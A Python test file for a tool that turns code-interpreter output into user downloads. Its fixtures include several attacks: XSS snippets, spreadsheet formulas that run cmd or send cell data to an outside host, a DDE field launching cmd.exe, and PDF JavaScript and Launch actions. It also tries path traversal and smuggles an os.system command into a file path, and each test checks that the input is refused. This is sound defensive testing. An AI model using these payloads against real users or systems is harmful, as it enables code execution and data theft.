"""attach_file: a file the code interpreter wrote reaches the user as a download, without the model retyping it,
and only when it is a common, passive format whose content matches its extension.
"""

import asyncio
import io
import subprocess
import sys
import zipfile

import pytest
from openpyxl import Workbook

from kdkp_office import attach_check, office_service
from tests.tool_loader import load_tool

FILES_TOOL = load_tool("files_tool")


def _xlsx(**cells) -> bytes:
    wb = Workbook()
    for ref, value in (cells or {"A1": "Fall", "A2": "JSD-1"}).items():
        wb.active[ref] = value
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


def _with_member(data: bytes, name: str, content: bytes) -> bytes:
    src = zipfile.ZipFile(io.BytesIO(data))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as dst:
        for info in src.infolist():
            dst.writestr(info, src.read(info.filename))
        dst.writestr(name, content)
    return out.getvalue()


def _replace_member(data: bytes, name: str, content: bytes) -> bytes:
    src = zipfile.ZipFile(io.BytesIO(data))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as dst:
        for info in src.infolist():
            dst.writestr(info, content if info.filename == name else src.read(info.filename))
    return out.getvalue()


def _pdf(body: bytes = b"") -> bytes:
    return b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog " + body + b" >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"


LIMIT = 10_000_000


# --- the allowlist and content checks ----------------------------------------------------------------------


def test_a_plain_workbook_passes():
    checked = attach_check.check("daten.xlsx", _xlsx(), LIMIT)
    assert checked.content_type.endswith("spreadsheetml.sheet")


@pytest.mark.parametrize(
    "name", ["seite.html", "bild.svg", "daten.xml", "code.js", "archiv.zip", "makro.xlsm", "alt.xls", "x.exe", "x"]
)
def test_other_formats_are_refused(name):
    with pytest.raises(attach_check.Rejected, match="cannot be attached"):
        attach_check.check(name, b"data", LIMIT)


def test_content_must_match_the_extension():
    with pytest.raises(attach_check.Rejected, match="not a valid xlsx"):
        attach_check.check("daten.xlsx", b"<html><script>alert(1)</script></html>", LIMIT)
    with pytest.raises(attach_check.Rejected, match="not a PNG"):
        attach_check.check("bild.png", b"<svg onload=alert(1)>", LIMIT)
    with pytest.raises(attach_check.Rejected, match="not a PDF"):
        attach_check.check("x.pdf", b"<html></html>", LIMIT)


def test_size_limit():
    with pytest.raises(attach_check.Rejected, match="at most"):
        attach_check.check("a.txt", b"x" * 11, 10)


@pytest.mark.parametrize(
    "member",
    [
        "xl/vbaProject.bin",
        "xl/activeX/activeX1.xml",
        "xl/embeddings/oleObject1.bin",
        "xl/externalLinks/l1.xml",
        "xl/connections.xml",
    ],
)
def test_workbooks_with_code_or_external_data_are_refused(member):
    with pytest.raises(attach_check.Rejected, match="cannot be attached"):
        attach_check.check("daten.xlsx", _with_member(_xlsx(), member, b"x"), LIMIT)


def test_macro_content_type_is_refused():
    data = _xlsx()
    types = (
        zipfile
        .ZipFile(io.BytesIO(data))
        .read("[Content_Types].xml")
        .replace(b"sheet.main+xml", b"sheet.macroEnabled.main+xml")
    )
    with pytest.raises(attach_check.Rejected, match="macros"):
        attach_check.check("daten.xlsx", _replace_member(data, "[Content_Types].xml", types), LIMIT)


@pytest.mark.parametrize("formula", ['=cmd|" /C calc"!A0', '=WEBSERVICE("https://x.example/?d="&A1)', "=RTD(1,2)"])
def test_formulas_that_reach_out_are_refused(formula):
    with pytest.raises(attach_check.Rejected, match="formula"):
        attach_check.check("daten.xlsx", _xlsx(A1=formula), LIMIT)


def test_ordinary_formulas_pass():
    attach_check.check("daten.xlsx", _xlsx(A1=1, A2=2, A3="=SUM(A1:A2)"), LIMIT)


def test_remote_template_is_refused_but_hyperlinks_pass():
    rel = (
        b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        b'<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/%s" '
        b'Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>'
    )
    data = _with_member(_xlsx(), "xl/worksheets/_rels/sheet1.xml.rels", rel % b"hyperlink")
    attach_check.check("daten.xlsx", data, LIMIT)
    data = _with_member(_xlsx(), "xl/worksheets/_rels/sheet1.xml.rels", rel % b"attachedTemplate")
    with pytest.raises(attach_check.Rejected, match="outside the file"):
        attach_check.check("daten.xlsx", data, LIMIT)


def test_docx_dde_field_is_refused():
    docx = pytest.importorskip("docx")
    doc = docx.Document()
    doc.add_paragraph("Hallo")
    out = io.BytesIO()
    doc.save(out)
    attach_check.check("brief.docx", out.getvalue(), LIMIT)
    xml = zipfile.ZipFile(io.BytesIO(out.getvalue())).read("word/document.xml")
    xml = xml.replace(b"<w:t>Hallo</w:t>", b'<w:instrText> DDEAUTO c:\\\\windows\\\\cmd.exe "/k calc" </w:instrText>')
    with pytest.raises(attach_check.Rejected, match="DDE"):
        attach_check.check("brief.docx", _replace_member(out.getvalue(), "word/document.xml", xml), LIMIT)


@pytest.mark.parametrize(
    "body",
    [
        b"/OpenAction << /S /JavaScript /JS (app.alert(1)) >>",
        b"/Names << /J#61vaScript 2 0 R >>",
        b"/AA << /O << /S /Launch /F (cmd.exe) >> >>",
        b"/Names << /EmbeddedFiles 3 0 R >>",
    ],
)
def test_pdf_with_active_content_is_refused(body):
    with pytest.raises(attach_check.Rejected, match="PDF contains"):
        attach_check.check("x.pdf", _pdf(body), LIMIT)


def test_pdf_javascript_hidden_in_a_compressed_stream_is_refused():
    import zlib

    hidden = zlib.compress(b"<< /S /JavaScript /JS (app.alert(1)) >>")
    data = _pdf() + b"2 0 obj\n<< /Type /ObjStm /Filter /FlateDecode >>\nstream\n" + hidden + b"\nendstream\nendobj\n"
    with pytest.raises(attach_check.Rejected, match="JavaScript"):
        attach_check.check("x.pdf", data, LIMIT)


def test_plain_pdf_with_a_view_action_passes():
    attach_check.check("x.pdf", _pdf(b"/OpenAction [3 0 R /FitH null]"), LIMIT)  # fpdf2 writes this


def test_csv_formula_cells_become_text_numbers_keep_their_sign():
    text = 'Name;Wert;Notiz\nMeier;-12.5;=HYPERLINK("https://x.example")\nMüller;+41;@SUM(1)\n'
    checked = attach_check.check("daten.csv", text.encode(), LIMIT)
    out = checked.data.decode("utf-8-sig")
    assert "-12.5" in out and "+41" in out and "'=HYPERLINK" in out and "'@SUM(1)" in out
    assert checked.notes and "2 cell" in checked.notes[0]
    assert checked.data.startswith(b"\xef\xbb\xbf")


def test_text_must_be_utf8():
    with pytest.raises(attach_check.Rejected, match="UTF-8"):
        attach_check.check("a.txt", "Grüsse".encode("latin-1"), LIMIT)
    with pytest.raises(attach_check.Rejected, match="binary"):
        attach_check.check("a.csv", b"a,b\x00c", LIMIT)


# --- the tool: reads the file in the interpreter, checks it, stores and attaches it --------------------------


@pytest.fixture
def sandbox(tmp_path, monkeypatch):
    """A local stand-in for the user's code interpreter: runs the reader code with ATTACH_DIR in tmp_path."""
    root = tmp_path / "uploads"
    root.mkdir()
    monkeypatch.setattr(office_service, "ATTACH_DIR", str(root))
    seen = {}

    async def run(code, event_call, metadata):
        seen["code"] = code
        return subprocess.run(
            [sys.executable, "-I", "-c", code], capture_output=True, text=True, check=True, cwd=root
        ).stdout

    stored = {}

    async def persist(data, name, content_type, uid, preview="", extra_meta=None):
        stored.update(data=data, name=name, content_type=content_type, meta=extra_meta)
        return "file-1"

    async def attach(file_id, name, *a, **k):
        stored["attached"] = (file_id, name)

    monkeypatch.setattr(office_service, "_run_in_interpreter", run)
    monkeypatch.setattr(office_service, "persist", persist)
    monkeypatch.setattr(office_service, "attach", attach)
    return root, stored, seen


def _attach(path, filename=None):
    return asyncio.run(FILES_TOOL.Tools().attach_file(path, filename, __user__={"id": "u"}))


def test_attaches_a_workbook_the_code_wrote(sandbox):
    root, stored, _ = sandbox
    (root / "testdaten.xlsx").write_bytes(_xlsx())
    result = _attach(f"{root}/testdaten.xlsx", "Polizeidaten Demo")
    assert result.startswith("Created") and "Polizeidaten Demo.xlsx" in result
    assert stored["attached"] == ("file-1", "Polizeidaten Demo.xlsx")
    assert stored["data"] == (root / "testdaten.xlsx").read_bytes()
    assert stored["meta"] == {"source": "code_interpreter"}


def test_bare_file_name_is_looked_up_in_the_upload_dir(sandbox):
    root, stored, _ = sandbox
    (root / "a.csv").write_text("x,y\n1,2\n", encoding="utf-8")
    assert _attach("a.csv").startswith("Created")
    assert stored["content_type"] == "text/csv"


def test_paths_outside_the_upload_dir_are_refused_before_anything_runs(sandbox):
    _, stored, seen = sandbox
    for path in ("/etc/passwd.txt", "../../etc/x.txt", "/mnt/uploads/../../x.txt"):
        assert "only files in" in _attach(path)
    assert not seen and not stored


def test_a_symlink_out_of_the_upload_dir_is_refused(sandbox, tmp_path):
    root, stored, _ = sandbox
    (tmp_path / "secret.txt").write_text("geheim", encoding="utf-8")
    (root / "link.txt").symlink_to(tmp_path / "secret.txt")
    assert "only files in" in _attach("link.txt")
    assert not stored


def test_missing_file_lists_what_is_there(sandbox):
    root, _, _ = sandbox
    (root / "da.xlsx").write_bytes(_xlsx())
    result = _attach("weg.xlsx")
    assert "does not exist" in result and "da.xlsx" in result


def test_refused_format_never_reaches_the_interpreter(sandbox):
    _, stored, seen = sandbox
    assert "cannot be attached" in _attach("seite.html")
    assert not seen and not stored


def test_rejected_content_is_not_stored(sandbox):
    root, stored, _ = sandbox
    (root / "fake.xlsx").write_bytes(b"<html><script>alert(1)</script></html>")
    result = _attach("fake.xlsx")
    assert result.startswith("Error: the file was not attached") and not stored


def test_path_is_data_not_code(sandbox):
    root, stored, _ = sandbox
    result = _attach('x"); import os; os.system("touch pwned"); print(".txt')
    assert "does not exist" in result and not stored
    assert not (root / "pwned").exists()


def test_too_big_is_refused_in_the_interpreter(sandbox):
    root, stored, _ = sandbox
    (root / "gross.txt").write_bytes(b"x" * 100)
    tools = FILES_TOOL.Tools()
    tools.valves.attach_max_bytes = 10
    result = asyncio.run(tools.attach_file("gross.txt", __user__={"id": "u"}))
    assert "at most" in result and not stored
